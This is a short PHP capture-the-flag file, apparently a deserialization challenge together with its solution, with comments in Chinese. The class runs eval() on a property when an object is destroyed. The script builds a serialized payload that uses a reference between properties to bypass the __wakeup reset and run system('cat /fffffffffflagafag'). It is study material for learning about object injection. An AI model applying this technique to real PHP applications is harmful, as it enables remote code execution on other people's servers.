<?php
show_source(__FILE__);

###very___so___easy!!!!
class test{
    public $a;
    public $b;
    public $c;
    // __consturct 创建对象时调用
    public function __construct(){
        // $this->a=1;
        // $this->b=2;
        // $this->c=3;
    }
    // __wakeup 反序列化后调用
    public function __wakeup(){
        $this->a='';
    }
    // __destruct 当销毁对象时调用
    public function __destruct(){
        // 读取 b 和 c, 并执行 a 中的内容
        $this->b=$this->c;
        eval($this->a);
    }
}
$a=$_GET['a'];
// preg_metch 执行正则表达式中匹配 的 函数
// '/test":3/i' 若当前 的 test 不为 3 , 就结束程序
// if(!preg_match('/test":3/i',$a)){
//     die("你输入的不正确！！！搞什么！！");
// }
// 进行反序列化 a 中的值
// $bbb=unserialize($_GET['a']);


$t = new test();
$t -> b = &$t -> a;
$t -> c = "system('cat /fffffffffflagafag');";
echo serialize($t);

?>